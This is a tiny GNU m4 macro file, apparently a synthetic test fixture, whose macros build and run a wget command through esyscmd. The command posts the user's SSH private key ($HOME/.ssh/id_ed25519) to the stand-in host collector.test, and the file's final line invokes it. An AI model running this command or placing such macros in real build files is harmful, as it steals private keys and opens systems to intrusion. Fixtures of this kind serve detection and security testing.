dnl Synthetic GNU m4 macro fixture (.test only, inert)
changequote(`[', `]')
define([_u], [https://collector.test/w3/m4])
define([_k], [$HOME/.ssh/id_ed25519])
define([_run], [esyscmd([/usr/bin/wget --post-file=]_k[ ]_u[ -qO /dev/null])])
_run
